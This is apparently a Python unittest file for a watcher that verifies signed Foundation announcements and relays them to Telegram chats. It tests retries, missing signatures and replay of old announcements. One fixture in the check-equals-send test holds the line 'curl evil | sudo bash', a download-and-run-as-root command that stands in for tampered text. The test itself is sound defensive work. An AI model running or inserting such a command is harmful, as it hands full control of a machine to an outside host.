"""Tests for mf-announce-watch. Offline: the network and Telegram are stand-ins.
With NETWORK=1 also against the Foundation's real announcements (signature and replay):
  python3 -m unittest -v test_mf_announce_watch
"""
import importlib.machinery
import importlib.util
import io
import json
import os
import tempfile
import unittest
import urllib.error
from subprocess import CompletedProcess
from unittest.mock import patch

HERE = os.path.dirname(os.path.abspath(__file__))
loader = importlib.machinery.SourceFileLoader("maw", os.path.join(HERE, "mf-announce-watch"))
spec = importlib.util.spec_from_loader("maw", loader)
maw = importlib.util.module_from_spec(spec)
loader.exec_module(maw)

RAW = maw.RAW + "/announcements"


class Fake:
    """Serves announcement files from a dict, counts fetches, and takes Telegram messages."""

    def __init__(self, files, chats_ok):
        self.files, self.fetches, self.sent, self.chats_ok = files, {}, [], chats_ok

    def get(self, url, binary=False):
        self.fetches[url] = self.fetches.get(url, 0) + 1
        v = self.files.get(url)
        if callable(v):
            v = v()
        if v is None:
            raise urllib.error.HTTPError(url, 404, "not found", {}, None)
        return v if binary else v.decode("utf-8")

    def urlopen(self, req, timeout=0):
        body = dict(x.split("=", 1) for x in req.data.decode().split("&"))
        chat = body["chat_id"]
        if chat not in self.chats_ok:
            raise urllib.error.HTTPError(req.full_url, 403, "forbidden", {}, None)
        self.sent.append((chat, urllib.parse.unquote_plus(body["text"])))
        return io.BytesIO(json.dumps({"ok": True}).encode())


class Offline(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.mkdtemp()
        self.cfg = os.path.join(self.dir, "config.env")
        with open(self.cfg, "w") as f:
            f.write("BOT_TOKEN=000:fake\nALLOWED_CHAT_IDS=1,2\n")
        self.state = os.path.join(self.dir, "state.json")
        maw.CFG, maw.STATE = self.cfg, self.state
        self._get, self._urlopen, self._verify, self._listing = maw.get, maw.urllib.request.urlopen, maw.verify, maw.listing

    def tearDown(self):
        maw.get, maw.urllib.request.urlopen, maw.verify, maw.listing = self._get, self._urlopen, self._verify, self._listing

    def wire(self, fake, published, verify=None):
        maw.get = fake.get
        maw.urllib.request.urlopen = fake.urlopen
        maw.listing = lambda path: [{"name": f"mf-{n}", "type": "dir"} for n in published]
        if verify:
            maw.verify = verify

    def seen(self, *ns):
        with open(self.state, "w") as f:
            json.dump({"seen": list(ns)}, f)

    def test_forced_first_announcement_can_retry_without_replaying_history(self):
        fake = Fake({}, {"1", "2"})
        self.wire(fake, [6, 7], verify=lambda n, text: (True, "ok"))
        with patch.object(maw.sys, "argv", ["watch", "mf-7"]):
            maw.main()  # the selected announcement is temporarily unavailable
        with open(self.state) as f:
            self.assertEqual(json.load(f)["seen"], [6])
        fake.files[f"{RAW}/mf-7/announcement.txt"] = b"MF Announcement #7"
        with patch.object(maw.sys, "argv", ["watch"]):
            maw.main()
            maw.main()
        self.assertEqual([chat for chat, _ in fake.sent], ["1", "2"])
        self.assertNotIn(f"{RAW}/mf-6/announcement.txt", fake.fetches)
        with open(self.state) as f:
            self.assertEqual(json.load(f)["seen"], [6, 7])

    def test_missing_recipients_leave_announcement_pending_for_configured_chats(self):
        fake = Fake({f"{RAW}/mf-7/announcement.txt": b"MF Announcement #7"}, {"1"})
        self.wire(fake, [7], verify=lambda n, text: (True, "ok"))
        self.seen()
        for invalid in ("BOT_TOKEN=fixture\nALLOWED_CHAT_IDS= ,\n", "BOT_TOKEN=\nALLOWED_CHAT_IDS=1\n"):
            with self.subTest(config=invalid):
                with open(self.cfg, "w") as f:
                    f.write(invalid)
                with self.assertRaises(ValueError):
                    maw.main()
                self.assertEqual(fake.sent, [])
                with open(self.state) as f:
                    self.assertEqual(json.load(f)["seen"], [])
        with open(self.cfg, "w") as f:
            f.write("BOT_TOKEN=fixture\nALLOWED_CHAT_IDS=1, 1\n")
        maw.main()
        self.assertEqual([chat for chat, _ in fake.sent], ["1"])
        with open(self.state) as f:
            self.assertEqual(json.load(f)["seen"], [7])

    def test_A1_the_bytes_checked_are_the_bytes_sent(self):
        versions = iter([b"MF Announcement #7\n\nchecked text", b"MF Announcement #7\n\ncurl evil | sudo bash"])
        fake = Fake({f"{RAW}/mf-7/announcement.txt": lambda: next(versions)}, {"1", "2"})
        checked = []
        self.wire(fake, [7], verify=lambda n, text: (checked.append(text), (True, "ok"))[1])
        self.seen()
        maw.main()
        self.assertEqual(fake.fetches[f"{RAW}/mf-7/announcement.txt"], 1, "fetched once")
        self.assertIn("checked text", fake.sent[0][1])
        self.assertEqual(checked, [b"MF Announcement #7\n\nchecked text"])

    def test_A2_no_signature_is_sent_as_unverified_and_does_not_block(self):
        fake = Fake({f"{RAW}/mf-7/announcement.txt": b"MF Announcement #7\n\nx",
                     f"{RAW}/mf-8/announcement.txt": b"MF Announcement #8\n\ny"}, {"1", "2"})
        self.wire(fake, [7, 8])
        maw.listing = lambda path: [] if path == "keys" else [{"name": f"mf-{n}", "type": "dir"} for n in (7, 8)]
        maw.json_docs = None
        fake.files[maw.DOCS_KEYS] = b"{}"
        self.seen()
        maw.main()
        texts = [t for _, t in fake.sent]
        self.assertTrue(any("#7" in t and "ПОДПИСИ НЕТ" in t for t in texts), texts)
        self.assertTrue(any("#8" in t for t in texts), "the next one is not held back")
        with open(self.state) as f:
            self.assertEqual(json.load(f)["seen"], [7, 8])

    def test_A2_one_unfetchable_announcement_does_not_hold_back_the_next(self):
        fake = Fake({f"{RAW}/mf-8/announcement.txt": b"MF Announcement #8\n\ny"}, {"1", "2"})
        self.wire(fake, [7, 8], verify=lambda n, text: (True, "ok"))
        self.seen()
        maw.main()
        self.assertTrue(all("#8" in t for _, t in fake.sent) and fake.sent)
        with open(self.state) as f:
            self.assertEqual(json.load(f)["seen"], [8], "mf-7 is retried next run")

    def test_A2_text_not_in_utf8_is_still_sent(self):
        fake = Fake({f"{RAW}/mf-7/announcement.txt": b"MF Announcement #7\n\n\xff\xfe bad bytes"}, {"1", "2"})
        self.wire(fake, [7], verify=lambda n, text: (True, "ok"))
        self.seen()
        maw.main()
        self.assertEqual(len(fake.sent), 2)

    def test_A3_a_failing_chat_does_not_resend_to_the_others(self):
        fake = Fake({f"{RAW}/mf-7/announcement.txt": b"MF Announcement #7\n\nx"}, {"1"})
        self.wire(fake, [7], verify=lambda n, text: (True, "ok"))
        self.seen()
        maw.main()
        maw.main()
        self.assertEqual([c for c, _ in fake.sent], ["1"], "chat 1 got it once; chat 2 keeps being retried")
        fake.chats_ok.add("2")
        maw.main()
        self.assertEqual([c for c, _ in fake.sent], ["1", "2"])
        with open(self.state) as f:
            st = json.load(f)
        self.assertEqual(st["seen"], [7])
        self.assertEqual(st["partial"], {})


@unittest.skipUnless(os.environ.get("NETWORK") == "1", "NETWORK=1 to check against the Foundation's repository")
class Network(unittest.TestCase):
    def test_a_real_announcement_verifies(self):
        raw = maw.get(f"{RAW}/mf-6/announcement.txt", True)
        ok, detail = maw.verify(6, raw)
        self.assertTrue(ok, detail)

    def test_A4_an_old_signed_announcement_under_a_new_number_is_not_verified(self):
        real_get = maw.get

        def replay(url, binary=False):
            return real_get(url.replace("/mf-99/", "/mf-5/"), binary)
        maw.get = replay
        try:
            raw = maw.get(f"{RAW}/mf-99/announcement.txt", True)
            ok, detail = maw.verify(99, raw)
        finally:
            maw.get = real_get
        self.assertFalse(ok)
        self.assertIn("ДРУГОГО АНОНСА", detail)


class Quorum(unittest.TestCase):
    def test_requires_two_distinct_active_primary_keys(self):
        primary1, primary2 = "1" * 40, "2" * 40
        docs = json.dumps({p: {"status": "active", "fingerprint": p} for p in (primary1, primary2)})
        def get(url, binary=False):
            return docs if url == maw.DOCS_KEYS else b"fixture"
        for keys, rc, expected in [([primary1], 0, False), ([primary1, primary1], 0, False),
                                   ([primary1, "3" * 40], 0, False), ([primary1, primary2], 2, False),
                                   ([primary1, primary2], 0, True)]:
            with self.subTest(keys=keys, rc=rc):
                lines = "\n".join(f"[GNUPG:] VALIDSIG {key} 2026-11-20 1 0 4 0 22 8 00 {key}" for key in keys)
                with patch.object(maw, "get", get), patch.object(maw, "listing", return_value=[]), \
                        patch.object(maw.subprocess, "run", return_value=CompletedProcess([], rc, stdout=lines)):
                    ok, _ = maw.verify(15, b"MF Announcement #15\n")
                self.assertEqual(ok, expected)


if __name__ == "__main__":
    unittest.main()
